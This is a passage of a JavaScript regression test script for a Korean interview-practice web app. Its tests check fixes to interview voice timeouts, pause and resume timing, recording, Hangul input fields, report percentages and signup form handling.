    let c = mk([]); vm.runInContext(fnSrc('async function deleteUserProfile(userId){') + '\nthis.f = deleteUserProfile;', c); await c.f('u1');
    ok(/지우지 못했어요/.test(toasts[0] || '') && !toasts.some(t => /삭제되었습니다/.test(t)) && c.state.selectedUserIds.has('u1'), '지우기 권한이 없어 0행이면 "지우지 못했어요" (예전엔 "삭제되었습니다"인데 그대로 이용)');
    toasts.length = 0; c = mk([{ id: 'u1' }]); vm.runInContext(fnSrc('async function deleteUserProfile(userId){') + '\nthis.f = deleteUserProfile;', c); await c.f('u1');
    ok(/삭제되었습니다/.test(toasts[0] || '') && !c.state.selectedUserIds.has('u1'), '실제로 지워졌으면 예전처럼');
    ok(/await renderAdmin\(\);\n  try\{ if\(state\.editingUserId === userId && document\.getElementById\('modal-admin-user'\)\.classList\.contains\('active'\)\) openAdminUserDetail\(userId\); \}catch\(_\)\{\}/.test(fnSrc('async function saveAdminUserInfo(){')), '수강생 정보를 저장하면 열린 상세 창을 다시 그림 (예전엔 끝난 날 안내가 예전 그대로)');
    ok(APP.includes('const fbNew = (state.fbNavRows || state.feedbackRows || []).filter(fbAlert).length;'), '현황 할 일 의견 수 = 메뉴 숫자와 같은 새로 읽은 목록');
    const lv = fnSrc('async function refreshLiveView('); ok(/if\(logs\.length >= 20000\)\{ logCap = true;[^\n]*\.eq\('event', 'login'\)/.test(lv) && /const lgs = loginLogs \|\| logs;/.test(lv) && /lgs\.forEach\(l=>\{ if\(l\.event==='login'/.test(lv), '활동이 2만 건에서 잘리면 로그인은 따로 받아 마지막 접속·로그인 수를 셈 (예전엔 "30일 접속 없음"으로 잘못)');
    const fbs = []; const note = { style: {}, textContent: '' }; const base = Array.from({ length: 500 }, (_, i) => ({ id: i, status: '처리 완료', created_at: '2026-12-0' + (9 - Math.floor(i / 100)) }));
    const c2 = vm.createContext({ state: {}, document: { getElementById: id => id === 'fb-note' ? note : null }, renderFeedback() {}, fbMarkSeen: r => fbs.push(r.length), fbAlert: r => r.status === '새 글',
      sb: { from: () => { const q = { _new: false, select() { return q; }, order() { return q; }, eq(k, v) { q._new = v === '새 글'; return q; }, lt() { return q; }, limit: async () => q._new ? { data: [{ id: 'old', status: '새 글', created_at: '2026-11-01' }], error: null } : { data: base, error: null } }; return q; } } });
    vm.runInContext(fnSrc('async function loadFeedback(force){') + '\nthis.f = loadFeedback;', c2); await c2.f();
    ok(c2.state.feedbackRows.length === 501 && c2.state.feedbackRows.some(r => r.id === 'old') && fbs[0] === 501 && note.style.display === '' && /최근 500건/.test(note.textContent), '500건이 넘으면 그보다 오래된 새 글도 붙이고 읽음 처리 · 최근 500건만 보인다고 알림');
  }
  console.log('[73] 면접관 목소리: 서버가 대답 없이 매달리면 10초에 끊고 브라우저 목소리로 (ttsFetch → ttsNoReply)');
  { const c = vm.createContext({ AbortController, setTimeout, clearTimeout, Object, Math, Error,
      fetch: (u, init) => new Promise((res, rej) => { init.signal.addEventListener('abort', () => { const e = new Error('The operation was aborted.'); e.name = 'AbortError'; rej(e); }); }) });
    vm.runInContext(fnSrc('function ttsNoReply(e){') + '\n' + fnSrc('function ttsFetch(url, init, ms){') + '\nthis.f = ttsFetch; this.nr = ttsNoReply;', c);
    let err = null; try{ await c.f('x', { method: 'POST' }, 20); }catch(e){ err = e; }
    ok(err && c.nr(err), '시간이 지나면 끊고 "network timeout" → ttsNoReply가 알아봄 (예전엔 끝없이 기다리며 면접관이 말없이 멈춤) ' + (err && err.message));
    c.fetch = async () => ({ ok: true }); const r = await c.f('x', null, 1000); ok(r && r.ok, '제때 오면 예전처럼');
    c.fetch = async () => { throw new Error('Failed to fetch'); }; err = null; try{ await c.f('x', null, 1000); }catch(e){ err = e; } ok(err && err.message === 'Failed to fetch', '다른 실패는 그대로 넘김');
    ok(APP.includes('await ttsFetch(storedUrl, null, 8000)'), '저장된 목소리 파일도 8초 제한');
  }
  console.log('[74] 면접 듣기: 인터넷이 잠깐 끊겨도 한 번은 다시 말로 · 이어 들은 답의 첫 말 시각 · 실전형 남은 시간');
  { const loop = fnSrc('  async run(');
    ok(/net = StenoListener\.failKind === 'network'[^\n]*this\._netFails = net \? \(this\._netFails\|\|0\) \+ 1 : 0; if\(net \? this\._netFails >= 2 :/.test(loop), "'network'는 두 번 잇따라야 글로 답하기로 (예전엔 한 번 끊기면 남은 질문 내내 글로만)");
    ok(/this\._netFails = 0;   \/\/ 2026-12-09/.test(loop) && /this\.typedMode = false; this\._netFails = 0;/.test(APP), '말로 받으면·새 면접이면 처음부터');
    const gap = (p, r) => { const c = vm.createContext({ p, r, Math }); vm.runInContext(loop.split('\n').find(l => l.includes('r.timing.firstSpeech = p.timing.firstSpeech + gap')).trim(), c); return c.r.timing.firstSpeech; };
    ok(gap({ text: '앞', timing: { firstSpeech: 1200, endAt: 5000 } }, { text: '뒤', timing: { listenStart: 9000, firstSpeech: 300 } }) === 5200, '멈췄다 이어 들으면 첫 말 시각 = 앞 첫 말 + 멈춘 사이 (예전엔 앞 것만 써서 뒤 시간 계산이 어긋남)');
    ok(/maxMs:\(this\.opt\.realMode && this\._curLimit \? Math\.max\(5000, this\._curLimit - \(this\._usedMs \|\| 0\)\)/.test(loop) && /this\._usedMs = \(this\._usedMs \|\| 0\) \+ Math\.max\(0,/.test(loop) && /this\._lastPartial = null; this\._usedMs = 0;/.test(loop), '실전형은 이미 들은 시간을 뺀 남은 시간만 (예전엔 멈췄다 이어 들으면 처음부터 — 생각할 시간 얻는 길)');
    ok(/emit\('listening', \{ resume:true \}\); startOnce\(\);/.test(loop), '이어 들을 때 resume 표시');
    ok(/if\(d && d\.resume\)\{ try\{ this\.ansT0 = Date\.now\(\) - \(StenoLoop\._usedMs \|\| 0\); \}catch\(_\)\{\} \}/.test(APP), '몰입형 답변 시계도 이어서');
  }
  console.log('[75] 답변 녹화: 멈추면 같이 멈추고 이어 들으면 이어서 (SelfCam.pause·begin(resume))');
  { const log = []; const rec = { state: 'recording', pause() { this.state = 'paused'; log.push('pause'); }, resume() { this.state = 'recording'; log.push('resume'); } };
    const c = vm.createContext({ state: {}, FaceCoach: { newAcc: () => ({}), startSeg() {} } });
    vm.runInContext(obj('SelfCam') + '\nthis.S = SelfCam;', c); const S = c.S; S.seg = { rec }; S.stopSeg = () => log.push('stopSeg'); S.enabled = () => false;
    S.pause(); S.begin(true); ok(log.join() === 'pause,resume' && S.seg.rec === rec, '멈춤 → 이어서: 같은 녹화를 이어 감 (예전엔 앞부분 영상·표정 기록을 버리고 새로) ' + log.join());
    log.length = 0; S.begin(false); ok(log[0] === 'stopSeg', '새 질문이면 예전처럼 새로');
    ok(/StenoLoop\.pause\(\); try\{ SelfCam\.pause\(\); \}catch\(_\)\{\}/.test(fnSrc('function dialogPause(')) && /SelfCam\.begin\(!!\(d && d\.resume\)\)/.test(APP), '면접 멈춤·이어 듣기에 연결');
  }
  console.log('[76] 화면 잠김·이어폰 버튼·잠자기: 면접 중 멈춤과 시간');
  { const sp = APP.split('\n').find(l => l.includes("if(document.visibilityState === 'hidden' && !state.dialogPaused){ setTimeout(()=>{"));
    ok(sp && /StenoLoop\.running\)\{ dialogPause\(\);/.test(sp) && /state\.autoPaused = true;/.test(sp), '면접관이 말하는 중 탭을 떠나도 자동 멈춤 (예전엔 듣는 중일 때만)');
    const handlers = {}; let paused = 0; const els = [{ srcObject: null, pause() { paused++; } }, { srcObject: {}, pause() { paused++; } }];
    const c = vm.createContext({ navigator: { mediaSession: { setActionHandler: (k, f) => { handlers[k] = f; } } }, interviewInProgress: () => true, document: { querySelectorAll: () => els } });
    vm.runInContext(L.find(l => l.includes('navigator.mediaSession.setActionHandler')), c);
    handlers.pause(); handlers.stop(); ok(paused === 0, '면접 중 이어폰·키보드 멈춤 버튼은 무시 (예전엔 면접관 영상이 멈춰 화면이 굳음)');
    c.interviewInProgress = () => false; handlers.pause(); ok(paused === 1, '면접 밖에서는 재생 중인 소리·영상을 멈춤 (카메라 화면은 그대로)');
    const st = { interviewMode: 'dialog', dialogPaused: false, pausedMs: 0 }; let ip = true;
    const c2 = vm.createContext({ Date, state: st, interviewInProgress: () => ip, setInterval() {} }); vm.runInContext(L.find(l => l.startsWith('const SleepGap = {')) + '\nthis.G = SleepGap;', c2);
    c2.G.at = 0; c2.G.tick(5000); ok(st.pausedMs === 0, '5초 간격은 그대로');
    c2.G.tick(5000 + 600000); ok(st.pausedMs === 595000, 'PC가 10분 잠들었다 깨면 그 시간은 면접 시간에서 뺌 (예전엔 "면접 시간 14분"처럼 늘어남) ' + st.pausedMs);
    st.dialogPaused = true; c2.G.tick(5000 + 600000 + 900000); ok(st.pausedMs === 595000, '이미 멈춘 동안은 멈춤이 셈');
  }
  console.log('[77] 장치·녹화: 몰입형 녹화 마이크는 고른 마이크 · 장치 점검 중 웹캠 뽑힘');
  { ok(/this\.micStream = await DevicePref\.audio\(\{ echoCancellation: true, noiseSuppression: true \}\)/.test(APP), '몰입형 녹화 마이크도 장치 점검에서 고른 것 (예전엔 기본 마이크 — 다른 마이크 소리가 녹화됨)');
    const sc = fnSrc('async function startCamPreview(');
    ok(/vt\.addEventListener\('ended', \(\)=>\{ if\(setupCam\.stream !== stream\) return; setupCam\.stream = null;/.test(sc) && /카메라 연결이 끊겼어요/.test(sc), "웹캠을 뽑으면 '끊겼어요' (예전엔 멈춘 화면에 '연결됨')");
    ok(/devicechange[^\n]*!setupCam\.stream/.test(APP), '다시 꽂으면 미리보기를 다시 켬');
  }
  console.log('[78] 한글 입력 칸: 학교 관리 찾기·질문 모음 찾기·과제 양식·따옴표 든 질문');
  { ok(/this\.renderKeep\('schl-q'\)/.test(APP) && /this\.renderKeep\('schl-rq'\)/.test(APP) && /^  renderKeep\(id\)\{/m.test(APP), '학교 관리 학생·기록 찾기는 칸을 두고 나머지만 다시 그림 (예전엔 칸을 새로 만들어 "김ㅁ"처럼 글자가 끊김)');
    // 질문 모음: 찾을 때 칸은 그대로, 목록만
    const mkQ = () => { const els = {}; const body = { innerHTML: '' }; const c = vm.createContext({ escapeHtml: s => String(s), Debate: { orgs: [] }, document: { getElementById: id => id === 'qbr-b' ? body : (els[id] || null) } });
      vm.runInContext('const Q = {' + fnSrc('  body(html){ const b = document.getElementById(\'qbr-b\')') + '\n' + fnSrc('  async list(tid, keep){') + '\n ORDER: [\'인성\'], cache: new Map([[\'t\', [{ id: \'1\', qtype: \'인성\', question: \'갈등을 푼 경험\' }, { id: \'2\', qtype: \'인성\', question: \'민원 대처\' }]]]), title(){} }; this.Q = Q;', c); return { c, els, body }; };
    let { c, els, body } = mkQ(); await c.Q.list('t'); ok(/id="qbr-q"/.test(body.innerHTML) && /id="qbr-rest"/.test(body.innerHTML), '처음에는 칸과 목록을 같이 그림');
    const before = body.innerHTML; els['qbr-q'] = { id: 'qbr-q' }; els['qbr-rest'] = { innerHTML: '' }; c.Q.st.q = '갈등'; const kept = await c.Q.list('t', true);
    ok(kept === true && body.innerHTML === before && /갈등을 푼 경험/.test(els['qbr-rest'].innerHTML) && !/민원 대처/.test(els['qbr-rest'].innerHTML), '찾을 때는 칸을 다시 만들지 않고 목록만 (예전엔 칸을 새로 만들어 한글 조합이 끊김)');
    // 과제 양식: 다 읽어 다시 그려도 적던 값이 남음
    const log = []; const fe = { id: 'spt-title', focus() { log.push('focus'); } };
    const c2 = vm.createContext({ state: { adminView: 'sch-tasks' }, console, SchoolHelp: { repaint() {} }, document: { activeElement: fe, getElementById: id => id === 'spt-title' ? fe : null },
      School: { d: {}, sel: null, view: 'tasks', render() { log.push('render'); } } });
    vm.runInContext('const T = { form: { title: \'\' }, grab(){ log.push(\'grab\'); },' + fnSrc("  repaint(){ try{ if(School.d && !School.sel && ((state.adminView === 'sch-tasks'") + '\n}; this.T = T;', c2); c2.log = log;
    vm.runInContext('this.T.grab = function(){ log.push("grab"); }; var log = this.log;', c2); c2.T.repaint();
    ok(log.join() === 'grab,render,focus', '새 과제 양식을 쓰는 중 다시 그리면 값을 먼저 받아 두고 쓰던 칸으로 (예전엔 적던 제목·메모가 지워짐) ' + log.join());
    // 따옴표 든 질문
    const calls = []; const rows = [{ question_text: '"갈등" 경험', record_id: 1 }, { question_text: '다른 질문', record_id: 1 }];
    const mkA = () => { const c3 = vm.createContext({ console: { warn() {} }, Set, calls,
        sb: { from: () => { const q = { select() { return q; }, in(k, v) { calls.push(k); return q; }, order() { return q; } }; return q; } }, sbAllIn: async mk => { mk(); return { data: rows, error: null }; } });
      vm.runInContext('const G = {' + fnSrc('  async answersFor(recordIds, qTexts){') + '\n}; this.G = G;', c3); return c3; };
    let c3 = mkA(); let a = await c3.G.answersFor([1], ['"갈등" 경험']);
    ok(!calls.includes('question_text') && a.length === 1 && a[0].question_text === '"갈등" 경험', '질문에 큰따옴표가 있으면 서버에서 거르지 않고 기기에서 (예전엔 요청이 깨져 "불러오지 못했어요")');
    calls.length = 0; c3 = mkA(); a = await c3.G.answersFor([1], ['다른 질문']); ok(calls.includes('question_text') && a.length === 2, '보통 질문은 예전처럼 서버에서 거름');
  }
  console.log('[79] 입력: 경험 이름 이모지 반쪽 · 승인 캡처 HEIC');
  { const c = vm.createContext({ cutChars: (s, n) => { const t = String(s == null ? '' : s); if (t.length <= n) return t; return Array.from(t).slice(0, n).join(''); } });
    vm.runInContext('const E = {' + fnSrc('  autoTitle(){') + '\n cat(){ return null; } }; this.E = E;', c);
    c.E.v = { f: { s: 'ㄱ'.repeat(47) + '😀😀 아르바이트를 하며 손님 응대' } }; const t = c.E.autoTitle();
    ok(!/[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(^|[^\uD800-\uDBFF])[\uDC00-\uDFFF]/.test(t) && t.endsWith('…'), '이모지가 48번째에 걸려도 반쪽 글자가 남지 않음 (예전엔 연습 준비 저장을 DB가 통째로 거절)');
    ok(APP.includes('text: cutChars(title, 120), star:'), '저장할 때 120자 자르기도 글자 단위');
    ok(/isHeic = \/\\\.\(heic\|heif\)\$\/i\.test/.test(APP) && APP.includes('HEIC 사진 열기'), 'HEIC 캡처는 깨진 그림 대신 열기 링크 (크롬·엣지가 그리지 못함)');
  }
  console.log('[80] 긴 글·빈 값: 상담 참고 이름 칸·한마디 목록·의견함·기관 요약 인쇄·학과 없는 학생');
  { ok(APP.includes('.schl-help li{grid-template-columns:minmax(9em,1fr) minmax(0,auto) auto;}') && APP.includes('.schl-help .schl-link{flex-wrap:wrap;min-width:0;}'), "'다음 상담에 참고' 이름 칸은 최소 9em (예전엔 사유 칩이 둘이면 0에 가깝게 줄어 이름이 겹침)");
    ok(APP.includes('.rc-stu-list .schl-link{grid-template-columns:70px minmax(10em,1fr) minmax(0,auto) 64px}'), "'학생에게 남긴 한마디' 글 칸 최소 10em");
    ok(APP.includes('.fb-list{display:grid;gap:10px;grid-template-columns:minmax(0,1fr);}') && /\.fb-msg\{[^}]*overflow-wrap:anywhere;/.test(APP), '의견함 긴 주소가 카드를 화면 밖으로 넓히지 않음');
    ok(/CSS: `\.os-doc\{-webkit-print-color-adjust:exact;print-color-adjust:exact;\}/.test(APP), '기관 한 장 요약 인쇄에 칩 배경');
    const dr = fnSrc('  drawer(p){'); const hl = dr.split('\n').find(l => l.includes('<header class="schl-dr-h">'));
    const c = vm.createContext({ escapeHtml: s => String(s), LoginId: { label: e => e.split('@')[0] } }); const head = p => { c.p = p; return vm.runInContext('(' + JSON.stringify(hl.trim().replace(/^return /, '').replace(/;\s*$/, '')) + ')', c); };
    const m = hl.match(/<p>(\$\{escapeHtml\(\[\[p\.college[^<]*)<\/p>/); ok(!!m, '머리 줄은 있는 값만 이어 붙임');
    if (m) { const f = new vm.Script('`' + m[1] + '`'); c.p = { college: '', dept: '', email: 'abc@x.invalid', phone: '' }; ok(f.runInContext(c) === 'abc', '학과가 빈 학생 머리 줄이 " · abc"가 아님 ' + f.runInContext(c));
      c.p = { college: '경영대학', dept: '경영학과', email: 'abc@x.invalid', phone: '010' }; ok(f.runInContext(c) === '경영대학 경영학과 · abc · 010', '있으면 예전처럼'); }
    ok(APP.includes("<small>${p && p.dept ? escapeHtml(p.dept) + ' · ' : ''}${escapeHtml(x.kind || '의견')}"), '학교 의견 목록도 학과가 없으면 구분점 없이');
  }
  console.log('[81] 저장 뒤 예전 값: 면접 기록 목록·이용 중지·한마디 보고서·실력 변화');
  { const log = []; const home = { classList: { contains: () => false } };
    const c = vm.createContext({ state: { currentUser: { isAdmin: false } }, Promise, document: { getElementById: id => id === 'screen-dashboard' ? home : null },
      HistoryPage: { open: () => log.push('open'), render: () => log.push('render') }, renderDashboard: async () => { log.push('dash'); } });
    vm.runInContext(fnSrc('function openAllHistory(){') + '\nthis.f = openAllHistory;', c); c.f(); await ticks();
    ok(log.join() === 'open,dash,render', '결과 화면에서 열면 목록을 다시 읽어 다시 그림 (예전엔 방금 저장한 면접이 없음) ' + log.join());
    log.length = 0; home.classList.contains = () => true; c.f(); await ticks(); ok(log.join() === 'open', '홈에서 열면 예전처럼 (홈이 이미 읽은 목록)');
    ok(/USER_STATUSES\.concat\(u\.status && !USER_STATUSES\.includes\(u\.status\) \? \[u\.status\] : \[\]\)/.test(APP), "사용자 창 상태 목록에 지금 값('이용 중지')을 넣어 메모만 저장해도 풀리지 않음");
    ok(/if\(u\) Object\.assign\(u, \{ role, scope_depts: scope, status: st \}\);/.test(fnSrc('  async saveRole(uid){')), '학교 관리에서 역할·상태를 바꾸면 운영 설정 사용자 목록 값도');
    const rc = vm.createContext({ SchoolHelp: { key: 'k' } }); vm.runInContext('const R = { _rp: { key: 1 },' + fnSrc('  stale(){') + '\n}; this.R = R;', rc); rc.R.stale();
    ok(rc.R._rp === null && rc.SchoolHelp.key === '', '한마디 쓰기 뒤 보고서 절·안 읽은 한마디를 다시 읽음');
    ['L.push(r.data); this.stale();', 'if(i >= 0) L.splice(i, 1); this.stale();', 'L[i] = row; box._edit = null; this.stale();'].forEach(x => ok(APP.includes(x), '남기기·지우기·고치기 성공 뒤 stale: ' + x.slice(0, 18)));
    let calls = 0; let rows = [];
    const g = vm.createContext({ Growth: { answersFor: async () => { calls++; return rows; } }, axesFromFeedback: () => ({ 논리: 70 }), GW_AXES: ['논리'], nvScore: () => null, Math });
    vm.runInContext(fnSrc('const GrowthData = {') + '\nthis.G = GrowthData;', g);
    let a = await g.G.axesFor([{ id: 'r1' }]); a = await g.G.axesFor([{ id: 'r1' }]);
    ok(calls === 2 && !a[0].answers.length, '답변이 아직 없는 기록은 기억하지 않고 다음에 다시 읽음 (예전엔 새로고침 전까지 "항목 점수 없음")');
    rows = [{ record_id: 'r1', kind: 'main', feedback: 'x' }]; a = await g.G.axesFor([{ id: 'r1' }]); await g.G.axesFor([{ id: 'r1' }]);
    ok(calls === 3 && a[0].axes['논리'] === 70, '답변이 생기면 읽고 그 뒤로는 기억');
  }
  console.log('[82] 16-2 a~c: 가입 비밀번호 빈칸 · 기록 PDF 쪽 나눔 · 기록 창 문단');
  { const su = L.filter(l => /signup-pw2?'\)\.value/.test(l) || l.includes("v('signup-pw"));
    ok(su.length >= 3 && !su.some(l => /signup-pw2?'\)\.value\.trim\(\)/.test(l) || l.includes("this.v('signup-pw")), '가입 비밀번호 두 칸은 앞뒤 빈칸을 지우지 않음 (예전엔 지운 채 가입 → 같은 비밀번호로 로그인 안 됨) ' + su.length);
    const els = { 'signup-name': { value: ' 김학생 ' }, 'signup-pw': { value: 'abcd123 ' }, 'signup-pw2': { value: 'abcd123 ' } };
    const c = vm.createContext({ document: { getElementById: id => els[id] || null } });
    vm.runInContext('const SS = {' + fnSrc('  v(id){') + '\n' + fnSrc('  ok1(){').replace(/^(\s*ok1\(\)\{[^\n]*?pw2 = raw\('signup-pw2'\);)[\s\S]*$/, '$1 return { name, pw, pw2 }; },') + '\n}; this.SS = SS;', c);
    const r = c.SS.ok1(); ok(r.name === '김학생' && r.pw === 'abcd123 ' && r.pw2 === 'abcd123 ', '이름은 예전처럼 빈칸을 지우고 비밀번호는 그대로 ' + JSON.stringify(r));
    ok(APP.includes("avoid: ['.record-item', '.rec-pdf-head', '.record-q', '.record-a', '.rec-rubric']") && APP.includes('.rec-pdf .record-q,.rec-pdf .record-a,.rec-pdf .rec-rubric{break-inside:avoid;page-break-inside:avoid;}'), '기록 PDF: 한 쪽보다 긴 문항은 질문·답변·피드백 사이에서 끊김 (예전엔 글줄 가운데가 잘림)');
    ok(APP.includes('#modal-record .record-a-t{white-space:pre-wrap;}'), '기록 창(+PDF) 답변 문단 그대로');
  }
  console.log('[83] 12-10 이용 보고서 점수 분포 %: 합이 100');
  { const c = vm.createContext({ Math }); vm.runInContext('const S = {' + fnSrc('  rpPcts(ns, tot){') + '\n}; this.S = S;', c);
    const sum = a => a.reduce((x, y) => x + y, 0);
    const a = c.S.rpPcts([1, 1, 1, 0, 0], 3); ok(sum(a) === 100 && a.join() === '34,33,33,0,0', '1·1·1회 → 34·33·33% (예전 반올림은 33·33·33 = 99%) ' + a.join());
    const b = c.S.rpPcts([1, 1, 1, 1, 1, 1], 6); ok(sum(b) === 100, '1회씩 6칸 → 합 100 (예전 17×6 = 102%) ' + b.join());
    const d = c.S.rpPcts([5, 0, 3, 0, 2], 10); ok(d.join() === '50,0,30,0,20', '나누어떨어지면 그대로, 0회 칸은 0%');
    ok(c.S.rpPcts([0, 0], 0).join() === '0,0', '점수 기록 0건이면 모두 0 (나누기 0 없음)');
    let worst = 0; for (let n = 1; n <= 60; n++) for (let k = 0; k < 40; k++) { const ns = [0, 0, 0, 0, 0]; for (let i = 0; i < n; i++) ns[(i * 7 + k * 3 + (i * i) % 5) % 5]++; const p = c.S.rpPcts(ns, n); if (sum(p) !== 100 || p.some((x, i) => Math.abs(x - ns[i] / n * 100) >= 1 || (!ns[i] && x))) worst++; }
    ok(worst === 0, '1~60회 여러 나뉨 2,400가지 모두 합 100·칸마다 1% 안쪽·0회 칸 0% (틀린 것 ' + worst + ')');
    ok(APP.includes('<small>${bandPct[bi]}%</small>') && !APP.includes('<small>${pct(n, A.scN)}%</small>'), '보고서 점수 분포가 새 % 를 씀');
  }
  console.log('[84] 12-10 결과 화면 다시 연습하기: 첫 면접 직후 난이도');
  { const line = fnSrc('  open(mode, kind){').split('\n').find(l => l.includes('const first = '));
    const expr = (line || '').replace(/^.*const first = /, '').replace(/;\s*\/\/.*$/, '').replace(/;$/, '');
    const run = (st, oldRec) => vm.runInNewContext('(function(){ return ' + expr + '; }).call(T)', { state: st, T: { oldRec } });
    ok(expr && run({ historyRecords: [], saveDone: false, savedRecordId: null }, undefined) === true, '기록이 없고 방금 저장도 없으면 첫 면접 → 하');
    ok(run({ historyRecords: [], saveDone: true, savedRecordId: 'r1' }, undefined) === false, '홈 목록이 아직 비어도 이 창에서 방금 저장했으면 첫 면접 아님 → 중 (예전엔 하)');
    ok(run({ historyRecords: [{}], saveDone: false, savedRecordId: null }, undefined) === false, '홈 목록에 기록이 있으면 예전처럼 중');
    ok(run({ historyRecords: [], saveDone: true, savedRecordId: 'rA' }, 'rA') === true, '공용 PC: 앞 사람이 저장한 기록(계정 바뀔 때 남은 id)은 세지 않음 → 다음 사람 첫 면접은 하');
    ok(run({ historyRecords: [], saveDone: true, savedRecordId: 'rB' }, 'rA') === false, '다음 사람이 직접 저장하면 첫 면접 아님');
    ok(run({ historyRecords: [], saveDone: false, savedRecordId: 'r1' }, undefined) === true, '저장이 끝나지 않았으면(실패·보관) 예전처럼 홈 목록으로');
    ok(/StartFlow\.s = null; StartFlow\.exps = \[\]; StartFlow\.oldRec = state\.savedRecordId \|\| null;/.test(APP), '계정이 바뀔 때 남은 기록 id를 적어 둠 (userScopeReset)');
    ok(/diff: first \? '하' : '중'/.test(fnSrc('  open(mode, kind){')), '난이도 기본값은 그대로 first로 정함');
  }
  done();
})().catch(e => { console.error(e); process.exit(1); });
